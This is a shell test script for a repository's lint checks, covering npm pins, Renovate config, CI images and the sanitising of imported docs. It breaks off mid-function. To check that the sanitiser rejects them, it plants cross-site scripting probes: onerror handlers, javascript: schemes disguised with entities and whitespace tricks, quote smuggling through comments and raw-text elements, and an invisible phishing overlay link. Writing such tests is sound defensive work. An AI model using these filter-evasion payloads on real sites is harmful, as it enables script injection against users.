#!/bin/sh
# Test for tools/ci/lint.sh, section "nothing stray at the root": it judges
# what git tracks, not what is on disk (issue #5); section "the npm pins live
# in tools/package.json only": a version named in a script, a lockfile entry
# without integrity, a range in the manifest, or npm dropped from Renovate's
# managers fails and names the file; and section "the imported docs carry no
# script": a handler or script tag in a stored section fails and names it; and
# the renovate.json section: a look-around in a customManagers matchString
# fails and names renovate.json (Renovate compiles these with RE2); and the
# .gitlab-ci.yml section: image variables are plain Docker Hub names pinned by
# digest and nothing names the Dependency Proxy (ai/agent-infra#65); and section
# "the shared door is self-contained" (ADR-0001, issue #16): a file in
# assets/door/ that imports from outside the folder, reads location.search or
# uses import.meta.url fails and is named, as is a site module that imports a
# file of the folder other than its index.js, a url() in door.css that reaches
# outside the folder, and an index.html whose door differs from markup.js; and
# section "the docs import is split" (issue #18): import_docs holding the token
# or an environment, publish_docs losing its environment, taking npm, or its
# artifact, or either job running anywhere but the schedule on dev; and section "the service worker's picture cache name" (audit #12, #21): MEDIA in
# sw.js must be orbit-media- plus the first 12 hex characters of a SHA-256 over the
# tracked picture files outside assets/docs/ (a change to a picture without a new
# name fails and names sw.js and the expected name; a change only under
# assets/docs/ does not). And section "the pages carry a Content-Security-Policy" (audit #12): a page without the meta,
# with it after a script, link or style, with an inline script and no matching hash, a stale hash, 'unsafe-inline' or
# 'unsafe-eval' in script-src, no object-src 'none' or base-uri 'self', or an inline event handler fails and names the
# page (cases c0-c8). And section "no real names, host logins or private addresses" (#56): a private or
# shared-space IPv4 address in a tracked text file fails and names file:line without printing the address, an
# edit to the one LICENSE line the owner keeps fails and names LICENSE:3, and a documentation address passes (cases n1-n3). The same section also refuses history carrying a banned
# email (#56, decision 8a): a commit reachable from HEAD whose author or committer email is banned (stored only
# as sha256 digests) fails and names the commit by short id and the field, author or committer, never the
# address; a commit with an invented address is not reported. The tests plant the digest of an invented address
# in NO_REAL_NAMES_EXTRA_EMAIL_DIGESTS (comma-separated sha256 of the lower-cased address, added to the banned
# set for tests): cases n4 (invented address, not reported), n5 (author) and n6 (committer).
# Hardening (#60), cases n0 and n7 onward (invented values only, planted as sha256 digests in NO_REAL_NAMES_EXTRA_WORD_DIGESTS,
# NO_REAL_NAMES_EXTRA_LOGIN_DIGESTS and NO_REAL_NAMES_EXTRA_EMAIL_DIGESTS): a banned word, login or email in tracked text;
# a file holding a NUL byte, and UTF-16 files with a byte-order mark, are still scanned; banned words, logins and private
# addresses in file and directory paths; banned values in the whole commit message
# (body and trailers), and banned logins and emails (not the word: owner decision 4b) in author and committer names; AI attribution in a commit message; link-local and unique-local addresses. The section is judged by
# the guard's own verdict (it prints "no-real-names: ok" only when it passes), and a file:line match is a whole-token
# match (README.md:12 does not match README.md:123), checked in case n0.
# And the "docs import is split" section reads .gitlab-ci.yml as YAML, not line by line (issue #52): a job that
# only mentions renovate.json or a renovate/ branch name, in a script line or a trailing comment, without joining
# the renovate environment is not refused (cases y1-y3); a job joining docs-import or renovate from a YAML shape
# a line reader does not see (a key with a trailing comment, a job in flow style, environment as a mapping,
# in flow style or after a comment) fails and names the job (cases y4-y9).
# A job that inherits a scoped environment without naming it is refused too, naming the job and the environment
# (cases y10-y15): extends: publish_docs; extends: [ .something, publish_docs ]; environment: !reference
# [publish_docs, environment]; extends a hidden template that names docs-import (the template is refused as well,
# case y14); and extends: renovate.
# Further refusals (issue #52 review, #59, #60; cases p1-p71): a YAML merge key after an explicit key in the same
# mapping (Ruby Psych lets the later << win, other readers keep the explicit key; a << first stays allowed; two << in one mapping are refused, a << list passes, cases p19-p20); a
# child pipeline (trigger: include, file or artifact); a package manager through !reference, or in
# publish_docs's before_script or after_script (its own, extended or from default:); services: on publish_docs or
# default:, or a changed publish_docs image; and import_docs expire_in of 999 hours or 2 days (24 hours and
# 30 minutes pass).
# And #92 (nothing on the site loads from a third party): the pages' policy naming an outside host for scripts, styles or fonts
# (cases c9-c14), and an outside address in a page's tags or styles, site.css or a site script (the site_case/site_ok cases,
# each refusal paired with a local equivalent and with a link to another site, which pass).
# And section test-map (ADR-0005, #95; cases t0-t16): an unmapped tracked file, a stale pattern, a test named
# nowhere or twice, a test in all or none, and a map test that is missing, in no real group, without a browser, gating
# outside its browsers or without seconds each fail and name it; the committed tree and the fixed forms pass.
#
#   sh tools/ci/lint-test.sh        run from anywhere inside the repository
#
# Works on a scratch copy of the current commit, so the checkout is untouched.
# shellcheck disable=SC2016 # the single quotes in this file hold JavaScript for node and fault text planted in a scratch copy, where the $ is literal
set -eu

root=$(git rev-parse --show-toplevel)
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT

git -C "$root" archive HEAD | tar -x -C "$tmp"
# the lint reads .gitlab-ci.yml with js-yaml from tools/node_modules (#52), which the archive leaves out:
# the scratch copy uses the checkout's install (npm ci --prefix tools), or the lint fails closed
[ ! -d "$root/tools/node_modules" ] || export NODE_PATH="$root/tools/node_modules"
cd "$tmp"
git init -q
# the scratch repo never leaves $tmp: the host's own commit hooks (the private-details check, set in the global
# git config) must not judge the made-up addresses the cases plant (#114)
export GIT_CONFIG_GLOBAL=/dev/null
git add -A
git -c user.name=t -c user.email=t@t commit -q -m base
# the names guard reads only commits not on main (#167): main stays at this base, and every case commits on a
# work branch, so the commits the cases plant are the new ones it judges
git checkout -q -B work
git branch -f main work

failed=0

# Case 1: present on disk but untracked -> the section passes.
mkdir -p .agents node_modules
echo x > .agents/x
echo x > node_modules/x
out=$(mktemp)
rc=0
sh tools/ci/lint.sh > "$out" 2>&1 || rc=$?
if [ "$rc" -eq 0 ] && ! grep -q "must not be committed" "$out"; then
  echo "ok   untracked .agents and node_modules pass"
else
  echo "FAIL untracked .agents and node_modules pass (exit $rc)"
  sed 's/^/     /' "$out"
  failed=1
fi

# Case 2: tracked package.json -> the section fails and names it.
echo '{}' > package.json
git add -f package.json
git -c user.name=t -c user.email=t@t commit -q -m "add package.json"
rc=0
sh tools/ci/lint.sh stray > "$out" 2>&1 || rc=$?
if [ "$rc" -ne 0 ] && grep -q "package.json must not be committed" "$out"; then
  echo "ok   tracked package.json fails"
else
  echo "FAIL tracked package.json fails (exit $rc)"
  sed 's/^/     /' "$out"
  failed=1
fi
# Cases (a)-(c) judge section "the imported docs carry no script". Case 2 left
# package.json tracked, which would fail lint for another reason: drop it first.
git rm -q package.json
git -c user.name=t -c user.email=t@t commit -q -m "drop package.json"

# Put html into the first section of assets/docs/$ppage that shows no picture
# (kept valid JSON) and commit it; prints the id of that section. $ppage is
# readme.json, or the first page after it holding such a section (#77): html
# put over a section that shows a picture would leave the picture used by no
# section, which the docs-shape section refuses, so the case would test that.
ppage=$(node -e '
  const fs = require("fs"), shows = (s) => s.html.includes("assets/docs/img/");
  const pages = fs.readdirSync("assets/docs").filter((f) => f.endsWith(".json") && f !== "index.json" && f !== "search.json").sort();
  console.log(["readme.json", ...pages].find((f) => pages.includes(f) && !JSON.parse(fs.readFileSync("assets/docs/" + f, "utf8")).sections.every(shows)) ?? "");
')
[ -n "$ppage" ] || { echo "FAIL every section of every docs page shows a picture: no section to poison"; exit 1; }
poison() {
  PAGE="$ppage" SECTION_HTML="$1" node -e '
    const fs = require("fs");
    const f = "assets/docs/" + process.env.PAGE;
    const j = JSON.parse(fs.readFileSync(f, "utf8"));
    const s = j.sections.find((x) => !x.html.includes("assets/docs/img/"));
    s.html = process.env.SECTION_HTML;
    fs.writeFileSync(f, JSON.stringify(j));
    console.log(s.id);
  '
  git add -A
  git -c user.name=t -c user.email=t@t commit -q -m "poison $ppage"
}

# Case (a): an onerror handler in an imported section -> fails, names file and section.
sid=$(poison '<p><img src="x" onerror="alert(1)"></p>')
rc=0
sh tools/ci/lint.sh docs-markup > "$out" 2>&1 || rc=$?
if [ "$rc" -eq 1 ] && grep -q "assets/docs/$ppage" "$out" && grep -q "$sid" "$out"; then
  echo "ok   an onerror handler in an imported section fails"
else
  echo "FAIL an onerror handler in an imported section fails (exit $rc, want 1 naming assets/docs/$ppage and $sid)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Case (b): a script element in an imported section -> fails.
sid=$(poison '<script>1</script>')
rc=0
sh tools/ci/lint.sh docs-markup > "$out" 2>&1 || rc=$?
if [ "$rc" -eq 1 ] && grep -q "assets/docs/$ppage" "$out" && grep -q "$sid" "$out"; then
  echo "ok   a script element in an imported section fails"
else
  echo "FAIL a script element in an imported section fails (exit $rc, want 1 naming assets/docs/$ppage and $sid)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Cases (b2)-(b13): what the sanitiser's own tokeniser could let through in
# hand-edited or hole-produced output (issue #12). Each of these passed the
# first version of the check, which looked at one tag with plain text matches;
# the check now reads attributes as a browser does. poison_case <label> <html>
# expects the lint to fail, naming the file and the section.
poison_case() {
  sid=$(poison "$2")
  rc=0
  sh tools/ci/lint.sh docs-markup > "$out" 2>&1 || rc=$?
  if [ "$rc" -eq 1 ] && grep -q "assets/docs/$ppage" "$out" && grep -q "$sid" "$out"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 naming assets/docs/$ppage and $sid)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
tab=$(printf '\t'); nl=$(printf '\n'); ctl=$(printf '\001')
nbsp=$(printf '\302\240'); vt=$(printf '\013'); bom=$(printf '\357\273\277')
poison_case "a hex-encoded letter in a javascript: scheme" '<a href="jav&#x61;script:alert(1)">x</a>'
poison_case "a decimal-encoded letter in a javascript: scheme" '<a href="&#106;avascript:alert(1)">x</a>'
poison_case "an encoded tab inside a scheme" '<a href="java&#9;script:alert(1)">x</a>'
poison_case "a tab inside a scheme" "<a href=\"java${tab}script:alert(1)\">x</a>"
poison_case "a newline inside an unquoted scheme" "<a href=java${nl}script:alert(1)>x</a>"
poison_case "an encoded vbscript: scheme" '<a href="&#x76;bscript:x">x</a>'
poison_case "an encoded data: scheme with an encoded colon" '<img src="&#100;ata&colon;text/html,x">'
poison_case "a handler after a slash" '<img/onerror=alert(1) src=x>'
poison_case "a handler straight after a closing quote" '<img src="x"onerror=alert(1)>'
poison_case "a handler after a control character" "<img${ctl}onerror=alert(1) src=x>"
poison_case "a handler after an attribute value holding a >" '<img alt=">" onerror=alert(1)>'
poison_case "an upper-case unquoted handler" '<IMG SRC=x ONERROR=alert(1)>'

# Case (b14): ordinary html that only looks like the above -> passes: an
# entity in a URL, "on x=" in text and in an attribute value, data: in prose.
# (#72: the img is the mark, a picture the docs-shape section allows.)
sid=$(poison '<p>Use <a href="https://example.com/a?b=1&amp;c=2">link</a> and <code>one = 1</code> on a=b, data: x</p><img alt="a onfoo=b" src="assets/img/mark.svg">')
rc=0
sh tools/ci/lint.sh > "$out" 2>&1 || rc=$?
if [ "$rc" -eq 0 ] && ! grep -q "carries script" "$out"; then
  echo "ok   ordinary html with entities, 'on x=' text and data: prose passes"
else
  echo "FAIL ordinary html with entities, 'on x=' text and data: prose passes (exit $rc, section $sid)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Cases (b15)-(b19): html the import never writes, which a browser reads
# differently from the check's tokeniser (an HTML comment, a doctype, a <?
# construct, a </ not followed by a letter, and the elements textarea, title,
# xmp, noembed, noframes, noscript and plaintext, whose content is raw text).
# The import writes such text escaped (&lt;!--), so a stored section holding
# any of them is refused outright. The attacker's quote opens inside one
# construct and closes inside another, so a handler hides in an attribute value.
poison_case "(b15) an html comment hiding a quote" '<!-- <a x=" --><img src=x onerror=alert(1)><!-- "> -->'
poison_case "(b16) a textarea holding a closing tag in an attribute" '<textarea><a title="</textarea><img src=x onerror=alert(1)>">x</a>'
poison_case "(b17) a <? construct hiding a quote" '<? <a x=" ><img src=x onerror=alert(1)><a x=" >'
poison_case "(b18) an upper-case noscript holding a closing tag in an attribute" '<NOSCRIPT><a title="</noscript><img src=x onerror=alert(1)>">x</a>'
poison_case "(b19) a </ not followed by a letter" '</ x="><img src=x onerror=alert(1)><a x="'

# Cases (b21)-(b29): the lint reads the html by the strict grammar the import
# writes, not by a browser's lenient one. The attacker hides a quote with a
# character a browser treats as space or name (a no-break space, a vertical tab,
# a byte-order mark) or with a construct the import never writes (an end tag
# with attributes, a < in text or in a value, an upper-case javascript: scheme).
# The import escapes every < as &lt;, so each of these is refused outright.
poison_case "(b21) a no-break space after = before a quote" "<a b=${nbsp}\"><img src=x onerror=alert(1)><a b=\"\">x</a>"
poison_case "(b22) a vertical tab after = before a quote" "<a b=${vt}\"><img src=x onerror=alert(1)><a b=\"\">x</a>"
poison_case "(b23) a byte-order mark after = before a quote" "<a b=${bom}\"><img src=x onerror=alert(1)><a b=\"\">x</a>"
poison_case "(b24) a no-break space inside a tag name" "<a${nbsp}b=\"><img src=x onerror=alert(1)><a b=\"\">x</a>"
poison_case "(b25) a no-break space ending an unquoted value" "<a b=x${nbsp}c=\"><img src=x onerror=alert(1)><a c=\"\">x</a>"
poison_case "(b26) an end tag carrying a quoted attribute" '</a b="><a c="><img src=x onerror=alert(1)><a d="">x</a>'
poison_case "(b27) an upper-case javascript: scheme" '<a href="JAVASCRIPT:alert(1)">x</a>'
poison_case "(b28) a < inside a quoted value" '<a title="<b>">x</a>'
poison_case "(b29) a bare < in text" '<p>a < b</p>'

# Cases (b31)-(b38) (audit 5, S1): the publish check is an allow-list of tags, each with its attributes and each
# attribute with the values it may hold, not a list of dangers. A double-quoted, well-formed tag is still refused
# when its tag, an attribute on it, or a value is off that table: an invisible full-page link, a fake heading, a
# player, a class the page styles for something else, a link that replaces the whole window. Cases (b36)-(b38) are
# what only an allow-list catches: a tag no danger list names, an address with no scheme, an attribute on the
# wrong tag. Case (b39) below is their pair: the whole grammar the import writes passes.
poison_case "(b31) a link carrying a style (a full-page invisible overlay)" '<a href="https://phish.example/" style="position:fixed;inset:0;opacity:0">x</a>'
poison_case "(b32) an id on a paragraph (ids are for headings)" '<p id="x">x</p>'
poison_case "(b33) a video element" '<video src="assets/docs/img/a.png"></video>'
poison_case "(b34) a link with a class off the list" '<a class="key" href="#docs/readme">x</a>'
poison_case "(b35) a link that targets the top window" '<a href="#docs/readme" target="_top">x</a>'
poison_case "(b36) a tag no danger list names (marquee)" '<marquee>x</marquee>'
poison_case "(b37) a protocol-relative link" '<a href="//evil.example/">x</a>'
poison_case "(b38) an attribute off its tag (data-lang on a paragraph)" '<p data-lang="sh">x</p>'

# Case (b20): what the import writes when a document mentions these words
# (escaped, in a code block; a diagram; a note) -> passes.
sid=$(poison '<pre class="code" data-lang="html"><code>&lt;!-- a --&gt; &lt;textarea&gt; &lt;?x&gt;</code></pre><figure class="diagram" data-mermaid><pre hidden>graph TD</pre><figcaption>a diagram, drawing…</figcaption></figure><aside class="alert note"><b>note</b><p>titled</p></aside>')
rc=0
sh tools/ci/lint.sh > "$out" 2>&1 || rc=$?
if [ "$rc" -eq 0 ] && ! grep -q "carries script" "$out"; then
  echo "ok   escaped comment, textarea and <? text in code, a diagram and a note pass"
else
  echo "FAIL escaped comment, textarea and <? text in code, a diagram and a note pass (exit $rc, section $sid)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Case (b30): the forms the import does write -> passes: a heading folded to
# ASCII (slugOf, 401a164) under a non-ASCII label, an apostrophe and entities
# in a value, an empty value (a picture with no alt text), a bare attribute,
# and a > in text.
sid=$(poison '<h2 id="cafe"><a class="anchor" href="#docs/x/cafe" aria-label="Link to this heading">#</a>Café &gt; a > b</h2><p>it'"'"'s <a href="https://e.com/a?b=1&amp;c='"'"'d'"'"'" target="_blank" rel="noopener">x</a></p><p><img src="assets/img/mark.svg" alt="" loading="lazy" /></p><figure data-mermaid><pre hidden>graph TD</pre></figure><br>')
rc=0
sh tools/ci/lint.sh > "$out" 2>&1 || rc=$?
if [ "$rc" -eq 0 ] && ! grep -q "carries script" "$out"; then
  echo "ok   the forms the import writes (non-ASCII, entities, empty and bare attributes) pass"
else
  echo "FAIL the forms the import writes (non-ASCII, entities, empty and bare attributes) pass (exit $rc, section $sid)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Case (b39) (audit 5, S1): a section carrying the whole grammar the import writes -> the full lint passes:
# headings with ids and anchor links, a link to another page, an outside link opening a new tab, a mailto link,
# bold and struck text, a code block with its language, a diagram with its caption, a note, task-list checkboxes,
# aligned table cells, and a picture copied into assets/docs/img/ (a real PNG named by its bytes, so the
# docs-shape section passes too) beside the mark.
pic=$(node -e '
  const fs = require("fs"), zlib = require("zlib"), crypto = require("crypto");
  const t = Array.from({ length: 256 }, (_, i) => { let c = i; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; return c >>> 0; });
  const crc = (b) => { let c = 0xffffffff; for (const x of b) c = t[(c ^ x) & 255] ^ (c >>> 8); return (c ^ 0xffffffff) >>> 0; };
  const chunk = (type, data) => { const l = Buffer.alloc(4); l.writeUInt32BE(data.length); const body = Buffer.concat([Buffer.from(type, "latin1"), data]); const c = Buffer.alloc(4); c.writeUInt32BE(crc(body)); return Buffer.concat([l, body, c]); };
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(1, 0); ihdr.writeUInt32BE(1, 4); ihdr[8] = 8; ihdr[9] = 2;
  const b = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk("IHDR", ihdr), chunk("IDAT", zlib.deflateSync(Buffer.from([0, 10, 20, 30]))), chunk("IEND", Buffer.alloc(0))]);
  const name = crypto.createHash("sha256").update(b).digest("hex").slice(0, 16) + ".png";
  fs.mkdirSync("assets/docs/img", { recursive: true });
  fs.writeFileSync("assets/docs/img/" + name, b);
  console.log(name);
')
sid=$(poison '<h2 id="setup-guide"><a class="anchor" aria-label="Link to this heading" href="#docs/readme/setup-guide">#</a>Setup guide</h2><h3 id="steps"><a class="anchor" aria-label="Link to this heading" href="#docs/readme/steps">#</a>Steps</h3><p>Run <b>this</b>, not <del>that</del>, as <a href="https://example.com/guide?a=1&amp;b=2" target="_blank" rel="noopener">the guide</a> says; see <a href="#docs/readme">the readme</a> or write to <a href="mailto:a@example.com">us</a>.</p><pre class="code" data-lang="sh"><code>npm ci --prefix tools</code></pre><figure class="diagram" data-mermaid><pre hidden>graph TD</pre><figcaption>a diagram</figcaption></figure><aside class="alert note"><b>Note</b><p>titled</p></aside><ul><li><input type="checkbox" checked disabled> done</li><li><input type="checkbox" disabled> to do</li></ul><table><thead><tr><th align="left">Name</th><th align="center">Role</th><th align="right">Count</th></tr></thead><tbody><tr><td align="left">Ann</td><td align="center">Lead</td><td align="right">3</td></tr></tbody></table><p><img src="assets/docs/img/'"$pic"'" alt="A shot"> <img src="assets/img/mark.svg" alt="Orbit"></p>')
rc=0
sh tools/ci/lint.sh > "$out" 2>&1 || rc=$?
if [ "$rc" -eq 0 ] && [ -n "$pic" ]; then
  echo "ok   (b39) a section carrying the whole grammar the import writes passes"
else
  echo "FAIL (b39) a section carrying the whole grammar the import writes passes (exit $rc, section $sid, picture ${pic:-none})"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Case (c): the committed docs as they are -> the section runs and passes.
rc=0
sh tools/ci/lint.sh > "$out" 2>&1 || rc=$?
if [ "$rc" -eq 0 ] && grep -q "the imported docs carry no script" "$out"; then
  echo "ok   the committed docs carry no script"
else
  echo "FAIL the committed docs carry no script (exit $rc, want 0 with the section's heading in the output)"
  sed 's/^/     /' "$out"
  failed=1
fi

# Cases (a)-(d) judge section "the npm pins live in tools/package.json only".
# Each commits one fault, runs the lint, then restores the previous state.
# Before the manifest and lockfile exist the cases FAIL with a clear line
# instead of stopping the run.
commit_all() {
  git add -A
  git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "$1"   # (a case may change nothing: m2 sets the name it already has)
}
# lint_to_out [SECTION...]: a case that expects a fault to be refused names the section that refuses it, so it
# pays for that section alone (#65); a wrong section leaves the fault unrefused and the case fails. A case that
# expects a pass, or that a section says nothing, runs the whole lint, where a wrong section would pass unseen.
# The names cases (names_lint, names_run) run their section alone either way: they judge only its own output.
lint_to_out() {
  rc=0
  sh tools/ci/lint.sh "$@" > "$out" 2>&1 || rc=$?
}

# Case (a): a package version named in a script (an install line for marked
# added to tools/ci/nightly-import.sh)
# (the line is built from parts: this file is itself a script the lint reads)
printf '%s\n' "npm i $(printf '%s@%s' marked 18.0.0)" >> tools/ci/nightly-import.sh
commit_all "pin in a script"
lint_to_out npm-pins
if [ "$rc" -eq 1 ] && grep -q "tools/ci/nightly-import.sh" "$out"; then
  echo "ok   a marked@ pin in a script fails"
else
  echo "FAIL a marked@ pin in a script fails (exit $rc, want 1 naming tools/ci/nightly-import.sh)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Case (b): an entry of the lockfile with no integrity -> fails, names the
# lockfile and the entry.
if [ ! -f tools/package-lock.json ]; then
  echo "FAIL a lockfile entry without integrity fails (tools/package-lock.json missing)"
  failed=1
else
  entry=$(node -e '
    const fs = require("fs");
    const f = "tools/package-lock.json";
    const j = JSON.parse(fs.readFileSync(f, "utf8"));
    const k = Object.keys(j.packages || {}).find((p) => p !== "" && j.packages[p].integrity);
    if (!k) process.exit(1);
    delete j.packages[k].integrity;
    fs.writeFileSync(f, JSON.stringify(j, null, 2) + "\n");
    console.log(k);
  ') || entry=""
  if [ -z "$entry" ]; then
    echo "FAIL a lockfile entry without integrity fails (tools/package-lock.json has no entry with integrity to remove)"
    failed=1
  else
    commit_all "lockfile entry without integrity"
    lint_to_out npm-pins
    if [ "$rc" -eq 1 ] && grep -q "tools/package-lock.json" "$out" && grep -q "$entry" "$out"; then
      echo "ok   a lockfile entry without integrity fails"
    else
      echo "FAIL a lockfile entry without integrity fails (exit $rc, want 1 naming tools/package-lock.json and $entry)"
      sed 's/^/     /' "$out"
      failed=1
    fi
    git reset -q --hard HEAD~1
  fi
fi

# Case (c): a range instead of an exact version in tools/package.json ->
# fails, names the manifest.
if [ ! -f tools/package.json ]; then
  echo "FAIL a range for marked in tools/package.json fails (tools/package.json missing)"
  failed=1
else
  node -e '
    const fs = require("fs");
    const f = "tools/package.json";
    const j = JSON.parse(fs.readFileSync(f, "utf8"));
    j.dependencies = j.dependencies || {};
    j.dependencies.marked = "^18.0.0";
    fs.writeFileSync(f, JSON.stringify(j, null, 2) + "\n");
  '
  commit_all "range for marked"
  lint_to_out npm-pins
  if [ "$rc" -eq 1 ] && grep -q "tools/package.json" "$out"; then
    echo "ok   a range for marked in tools/package.json fails"
  else
    echo "FAIL a range for marked in tools/package.json fails (exit $rc, want 1 naming tools/package.json)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
fi

# Case (d): Renovate no longer watches npm -> fails, names renovate.json.
if ! node -e '
  const j = JSON.parse(require("fs").readFileSync("renovate.json", "utf8"));
  process.exit((j.enabledManagers || []).includes("npm") ? 0 : 1);
'; then
  echo "FAIL removing npm from enabledManagers fails (renovate.json does not list npm in enabledManagers)"
  failed=1
else
  node -e '
    const fs = require("fs");
    const j = JSON.parse(fs.readFileSync("renovate.json", "utf8"));
    j.enabledManagers = j.enabledManagers.filter((m) => m !== "npm");
    fs.writeFileSync("renovate.json", JSON.stringify(j, null, 2) + "\n");
  '
  commit_all "renovate without npm"
  lint_to_out npm-pins
  if [ "$rc" -eq 1 ] && grep -q "renovate.json" "$out"; then
    echo "ok   removing npm from enabledManagers fails"
  else
    echo "FAIL removing npm from enabledManagers fails (exit $rc, want 1 naming renovate.json)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
fi

# Cases (e)-(f) judge the renovate.json check that no matchString of a
# customManagers item holds a look-around (Renovate compiles them with RE2,
# which has none, and rejects the whole config over one).
# The look-around is built from parts: this file is itself a script the lint reads.
la='(?'

# Case (e): a look-around in the first matchString -> fails, names renovate.json.
LOOK="${la}!x" node -e '
  const fs = require("fs");
  const j = JSON.parse(fs.readFileSync("renovate.json", "utf8"));
  j.customManagers[0].matchStrings[0] = process.env.LOOK;
  fs.writeFileSync("renovate.json", JSON.stringify(j, null, 2) + "\n");
'
commit_all "look-around in a matchString"
lint_to_out npm-pins
if [ "$rc" -eq 1 ] && grep -q "renovate.json" "$out"; then
  echo "ok   a look-around in a matchString fails"
else
  echo "FAIL a look-around in a matchString fails (exit $rc, want 1 naming renovate.json)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Case (f): the committed renovate.json as it is -> no matchString holds a
# look-around (named groups such as the depName one are fine), and the lint
# reports none.
bad=$(node -e '
  const j = JSON.parse(require("fs").readFileSync("renovate.json", "utf8"));
  const re = new RegExp("\\(\\?(?:=|!|<=|<!)");
  for (const m of j.customManagers || [])
    for (const s of m.matchStrings || [])
      if (re.test(s)) console.log(s);
')
lint_to_out
if [ -z "$bad" ] && ! grep -Eiq 'look-?(around|ahead|behind)' "$out"; then
  echo "ok   the committed renovate.json has no look-around"
else
  echo "FAIL the committed renovate.json has no look-around (exit $rc, matchString: $bad)"
  sed 's/^/     /' "$out"
  failed=1
fi

# Cases (g)-(h) judge the .gitlab-ci.yml section "job images are plain Docker
# Hub names pinned by digest, not pulled through the Dependency Proxy"
# (ai/agent-infra#65): the runner image cache serves Docker Hub by plain name, so
# a regression to the group Dependency Proxy prefix, a registry host in front of
# NODE_IMAGE, a missing digest, a direct MCR name for PLAYWRIGHT_IMAGE or any
# CI_DEPENDENCY_PROXY reference must fail.
# image_case <label> <named> <js>: <js> edits the string y (the file) and must
# change it; the lint must exit 1 naming .gitlab-ci.yml and <named>.
image_case() {
  Y="$(cat .gitlab-ci.yml)" JS="$3" node -e '
    let y = process.env.Y; const before = y;
    y = new Function("y", process.env.JS + "; return y;")(y);
    if (y === before) { console.error("the edit changed nothing"); process.exit(3); }
    require("fs").writeFileSync(".gitlab-ci.yml", y + "\n");
  ' || { echo "FAIL $1 (the test edit did not apply)"; failed=1; return; }
  commit_all "$1"
  lint_to_out proxy
  if [ "$rc" -eq 1 ] && grep -q "\.gitlab-ci\.yml: .*$2" "$out"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 naming .gitlab-ci.yml: $2)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
# (g) NODE_IMAGE back on the Dependency Proxy prefix
image_case "NODE_IMAGE through the Dependency Proxy prefix" "NODE_IMAGE must be a plain Docker Hub name" '
  y = y.replace("  NODE_IMAGE: node:", "  NODE_IMAGE: ${CI_DEPENDENCY_PROXY_GROUP_IMAGE_PREFIX}/library/node:");'
# (g2) the Renovate image (or anything else) back on the prefix
image_case "the Renovate image through the Dependency Proxy prefix" "refers to CI_DEPENDENCY_PROXY" '
  y = y.replace("name: renovate/renovate:", "name: ${CI_DEPENDENCY_PROXY_GROUP_IMAGE_PREFIX}/renovate/renovate:");'
# (g3) a login to the proxy in a script
image_case "a docker login to the Dependency Proxy" "refers to CI_DEPENDENCY_PROXY" '
  y = y.replace("    - sh tools/ci/nightly-publish.sh\n", "    - docker login -u $CI_DEPENDENCY_PROXY_USER -p $CI_DEPENDENCY_PROXY_PASSWORD $CI_DEPENDENCY_PROXY_SERVER\n    - sh tools/ci/nightly-publish.sh\n");'
# (g4) a registry host in front of NODE_IMAGE
image_case "NODE_IMAGE with a registry host" "NODE_IMAGE must be a plain Docker Hub name" '
  y = y.replace("  NODE_IMAGE: node:", "  NODE_IMAGE: docker.io/library/node:");'
# (g5) NODE_IMAGE without its digest
image_case "NODE_IMAGE without a digest" "NODE_IMAGE must" '
  y = y.replace(/(  NODE_IMAGE: node:\S+)@sha256:[a-f0-9]{64}/, "$1");'
# (g6) PLAYWRIGHT_IMAGE without its digest
image_case "PLAYWRIGHT_IMAGE without a digest" "PLAYWRIGHT_IMAGE must" '
  y = y.replace(/(  PLAYWRIGHT_IMAGE: \S+)@sha256:[a-f0-9]{64}/, "$1");'
# (g7) PLAYWRIGHT_IMAGE pulled direct from MCR, past the cache
image_case "PLAYWRIGHT_IMAGE with a direct mcr.microsoft.com name" "PLAYWRIGHT_IMAGE must" '
  y = y.replace("  PLAYWRIGHT_IMAGE: $CI_IMAGE_CACHE_MCR/", "  PLAYWRIGHT_IMAGE: mcr.microsoft.com/");'
# (g8) PLAYWRIGHT_IMAGE on the Docker Hub path or another image under the cache
image_case "PLAYWRIGHT_IMAGE naming another image under the MCR cache" "PLAYWRIGHT_IMAGE must" '
  y = y.replace("  PLAYWRIGHT_IMAGE: $CI_IMAGE_CACHE_MCR/playwright:", "  PLAYWRIGHT_IMAGE: $CI_IMAGE_CACHE_MCR/other:");'

# Case (h): the committed tree as it is -> the lint passes and has a heading
# for the section, a "==" line naming both "Docker Hub" and "Dependency Proxy".
lint_to_out
if [ "$rc" -eq 0 ] && grep -i '^==' "$out" | grep -i 'docker hub' | grep -iq 'dependency proxy'; then
  echo "ok   the committed .gitlab-ci.yml has the plain-image section and passes"
else
  echo "FAIL the committed .gitlab-ci.yml has the plain-image section and passes (exit $rc, want 0 with a == heading naming Docker Hub and Dependency Proxy)"
  sed 's/^/     /' "$out"
  failed=1
fi
# Cases (i)-(l) judge section "the shared door is self-contained" (ADR-0001).
# Each adds one offending line, runs the lint, and takes the commit back.
# door_case <label> <file> <line> <named>: the line appended to the file must
# fail the lint with a message naming <named>.
door_case() {
  printf '%s\n' "$3" >> "$2"
  commit_all "$1"
  lint_to_out door
  if [ "$rc" -eq 1 ] && grep -q "$4" "$out"; then
    echo "ok   $1 fails"
  else
